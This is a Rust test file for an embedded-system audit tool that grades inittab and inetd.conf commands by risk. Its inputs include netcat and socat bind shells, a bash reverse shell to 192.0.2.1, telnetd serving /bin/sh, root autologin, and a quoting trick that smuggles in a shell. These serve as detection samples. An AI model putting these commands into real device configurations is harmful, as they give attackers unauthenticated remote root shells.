//! Commands in inittab, and servers in inetd.conf.

mod common;

use common::{command, inittab_for, server};
use embedded_sec_init_service_audit::{FileInput, ImagePurpose};

fn assert_all(commands: &[&str], expected: &[&str]) {
    for text in commands {
        assert_eq!(command(text), expected, "{text}");
    }
}

#[test]
fn console_shell_in_every_spelling() {
    assert_all(
        &[
            "/bin/sh",
            "-/bin/sh",
            "'/bin/'sh",
            "/bin/s\\h",
            "sh -i",
            "bash --rcfile /opt/rc",
            "TERM=vt100 sh",
            "exec /bin/sh -l",
            "exec -a x sh",
            "busybox sh",
            "/bin/busybox ash",
            "env -i TERM=vt100 /bin/sh",
            "env - sh",
            "nice -n 5 sh",
            "nice -5 sh",
            "setsid cttyhack sh",
            "setsid cttyhack",
            "timeout -t 5 sh",
            "timeout 5 sh",
            "chroot /mnt",
            "chroot /mnt /bin/sh",
            "openvt -c 2 -- sh",
            "sh /dev/ttyS0",
            "sh </dev/ttyS0 >/dev/ttyS0 2>&1",
            "sh -c sh",
            "sh -c 'exec /bin/sh </dev/ttyS0'",
            "sh -xc \"sh\"",
            "sh dev/ttyS0",
            ". /dev/ttyS0",
            "python3 /dev/ttyS0",
            "exec 0</dev/ttyS0; sh",
            "echo $(true); sh",
            "true &>/opt/log sh",
            "linux32",
            "setarch x86_64",
            "su -",
            "su root",
            "su -c sh",
            "su root -c sh",
            "eval sh",
            "PATH=/bin; sh",
            "true && sh",
            "echo $(sh)",
            "if true; then sh; fi",
            "getty -n -l /bin/sh ttyS0",
            "agetty -n --login-program /bin/ash ttyS0",
            "python3",
            "start-stop-daemon -S -x /bin/sh",
            "start-stop-daemon -Sbx /bin/sh",
            "start-stop-daemon --start --pidfile /run/x --exec /bin/sh",
            "start-stop-daemon -S -x /bin/busybox -a sh",
            "start-stop-daemon -S -x /bin/busybox -- sh -i",
            "start-stop-daemon -S -x /bin/busybox sh",
        ],
        &["high CONSOLE-SHELL 1"],
    );
}

#[test]
fn logins() {
    assert_all(
        &[
            "/sbin/getty -L ttyS0 115200 vt100",
            "getty -l /bin/login ttyS0",
            "login",
            "sulogin",
        ],
        &["info CONSOLE-LOGIN 1"],
    );
    assert_all(
        &[
            "agetty -a root ttyS0",
            "agetty --noclear --autologin root ttyS0",
            "agetty --autologin=root ttyS0",
            "mingetty --autologin root tty1",
            "agetty -o '-f root' ttyS0",
            "login -f root",
            "/bin/busybox login -froot",
            "getty -l '/bin/login -f root' ttyS0",
        ],
        &["high AUTOLOGIN 1"],
    );
    assert_all(
        &["sulogin -e", "sulogin --force"],
        &["high SULOGIN-FORCE 1", "info CONSOLE-LOGIN 1"],
    );
    assert_all(
        &["getty -n -l /usr/bin/x ttyS0", "getty -l '/bin/login -p' ttyS0"],
        &["medium LOGIN-PROGRAM 1"],
    );
}

#[test]
fn scripts_and_unknown_programs_are_named() {
    assert_all(
        &[
            "/etc/init.d/rcS",
            "/opt/x.sh",
            "sh /opt/x",
            "sh -e /opt/x a",
            ". /opt/x",
            "python3 /opt/x.py",
        ],
        &["info SCRIPT 1"],
    );
    assert_all(&["/opt/x", "sshd -D", "httpd -h /srv"], &["info PROGRAM 1"]);
    // These run commands from their own configuration.
    assert_all(&["mdev -s", "ifup -a", "modprobe x"], &["info PROGRAM 1"]);
    assert_all(
        &["ip netns exec x /opt/x", "ip net e x /opt/x"],
        &["info PROGRAM 1"],
    );
    assert_all(&["/etc/init.d/telnetd start"], &[
        "info SCRIPT 1",
        "high CLEAR-TEXT 1",
    ]);
}

#[test]
fn writable_places() {
    assert_all(&["/tmp/x", "tmp/x", "/dev/shm/x"], &[
        "high WRITABLE 1",
        "info PROGRAM 1",
    ]);
    assert_all(
        &["sh /var/tmp/x", "/usr/../tmp/x.sh", ". /tmp/x", "python3 /tmp/x"],
        &["high WRITABLE 1", "info SCRIPT 1"],
    );
    assert_all(&["getty -l /tmp/x tty1"], &[
        "high WRITABLE 1",
        "medium LOGIN-PROGRAM 1",
    ]);
}

#[test]
fn network_services_started_directly() {
    assert_all(
        &[
            "/usr/sbin/telnetd -F",
            "busybox telnetd",
            "utelnetd",
            "telnetd -l /bin/login",
            "sh -c 'telnetd &'",
            "tcpsvd 0 99 login",
        ],
        &["high CLEAR-TEXT 1"],
    );
    assert_all(
        &["ftpd", "vsftpd", "udpsvd -E 0 69 tftpd /srv", "tcpsvd -c 5 0 21 ftpd"],
        &["medium CLEAR-TEXT 1"],
    );
    assert_all(
        &[
            "telnetd -l /bin/sh",
            "telnetd -E '/bin/sh -i'",
            "telnetd -E '/bin/login -f root'",
            "telnetd --exec-login=/bin/sh",
        ],
        &["high CLEAR-TEXT 1", "high NET-SHELL 1"],
    );
    assert_all(
        &[
            "tcpsvd 0 99 sh",
            "nc -l -p 99 -e /bin/sh",
            "socat TCP-LISTEN:99 EXEC:/bin/sh,pty",
        ],
        &["high NET-SHELL 1"],
    );
    assert_all(&["nc -l -p 99"], &["medium NET-TOOL 1"]);
    assert_all(&["gdbserver :99 /opt/x"], &["high DEBUG 1"]);
    // Quiet at the console, but here a port leads to it.
    assert_all(&["tcpsvd 0 99 cat /opt/x"], &["info PROGRAM 1"]);
}

#[test]
fn inetd_with_another_file() {
    assert_all(&["inetd", "inetd -f /etc/inetd.conf"], &[]);
    assert_all(
        &["inetd -f /opt/x.conf", "chroot /mnt inetd", "chroot /mnt sh -c inetd"],
        &["medium INETD-CONFIG 1"],
    );
}

#[test]
fn unclear_commands() {
    assert_all(
        &[
            "$X -i",
            "/bin/[s]h",
            "sh -c",
            "sh -c '$X'",
            "echo \"$(sh)\"",
            "/opt/x --run=/bin/sh",
            "eval a b",
            "start-stop-daemon -S",
            "start-stop-daemon -S -x /opt/x -a y",
            "nice -n 5",
            "busybox -sh",
            "sh $X",
            ". $X",
            "ip -batch /opt/x",
            "x{sh,-i}",
            // In bash the first quoted part ends behind the third quote.
            "true $'\\'' ; sh #'",
        ],
        &["medium UNCLEAR 1"],
    );
    assert_all(
        &["python3 -c 'import os; os.system(\"/bin/sh\")'", "python3 -i /opt/x"],
        &["medium UNCLEAR 1", "info SCRIPT 1"],
    );
    // Behind `$(...)` a `#` does not start a comment.
    assert_all(&["echo $(true)#; sh"], &[
        "medium HASH 1",
        "info PROGRAM 1",
        "high CONSOLE-SHELL 1",
    ]);
    assert_all(&["sh '/opt/x"], &["medium UNCLEAR 1", "info SCRIPT 1"]);
    let many = format!("/opt/x{}", " a".repeat(48));
    assert_eq!(command(&many), ["medium UNCLEAR 1", "info PROGRAM 1"]);
}

#[test]
fn nesting_has_a_limit() {
    let nested = |levels: usize| {
        (0..levels).fold("sh".to_owned(), |inner, _| {
            let quoted = inner.replace('\\', "\\\\").replace(' ', "\\ ");
            format!("sh -c {quoted}")
        })
    };
    assert_eq!(command(&nested(3)), ["high CONSOLE-SHELL 1"]);
    assert_eq!(command(&nested(4)), ["medium UNCLEAR 1"]);
}

#[test]
fn quiet_commands() {
    assert_all(
        &[
            "/bin/umount -a -r",
            "/sbin/swapoff -a",
            "/sbin/reboot",
            "mount -t proc proc /proc && mkdir -p /run",
            "echo sh > /dev/console",
            "start-stop-daemon -K -x /opt/x",
            "true # sh",
            "/sbin/init",
            "ip link set eth0 up",
            "busybox --install -s",
        ],
        &[],
    );
    // Another directory tree has an inittab of its own.
    assert_all(
        &["chroot /mnt /sbin/init", "start-stop-daemon -S -r /mnt -x /sbin/init"],
        &["info PROGRAM 1"],
    );
}

#[test]
fn a_shell_connected_with_the_network_is_serious_in_development_too() {
    let development = |process: &str| {
        let text = format!("::once:{process}\n");
        inittab_for(ImagePurpose::Development, FileInput::Supplied(text.as_bytes()))
    };
    assert_eq!(development("sh"), ["info CONSOLE-SHELL 1"]);
    assert_eq!(
        development("nc -l -p 99 </run/x | sh >/run/x"),
        ["medium NET-TOOL 1", "high NET-SHELL 1"]
    );
    assert_eq!(development("bash -i >&/dev/tcp/192.0.2.1/99 0>&1"), ["high NET-SHELL 1"]);
}

#[test]
fn a_number_sign_inside_a_word() {
    assert_all(&["/opt/x a#b"], &["medium HASH 1", "info PROGRAM 1"]);
}

#[test]
fn servers_of_inetd() {
    for text in ["/bin/sh sh -i", "/bin/busybox sh", "/bin/busybox -sh", "/bin/sh x"] {
        assert_eq!(server(text), ["high NET-SHELL 1"], "{text}");
    }
    for text in [
        "/usr/sbin/telnetd telnetd",
        "/usr/sbin/telnetd x",
        "/bin/busybox telnetd",
        "/usr/sbin/tcpd in.telnetd",
        "/usr/sbin/tcpd /usr/sbin/in.telnetd",
        "/bin/sh sh -c '/usr/sbin/telnetd -i'",
        "/bin/login login",
    ] {
        assert_eq!(server(text), ["high CLEAR-TEXT 1"], "{text}");
    }
    for text in ["/bin/cat cat /opt/x", "/usr/bin/env env", "/bin/busybox busybox"] {
        assert_eq!(server(text), ["info PROGRAM 1"], "{text}");
    }
    // A link to BusyBox starts what argv[0] says.
    for text in ["/bin/cat sh", "/opt/x -sh", "/opt/x telnetd"] {
        assert_eq!(server(text), ["medium UNCLEAR 1", "info PROGRAM 1"], "{text}");
    }
    assert_eq!(server("/bin/sh"), ["medium FIELDS 1", "high NET-SHELL 1"]);
}
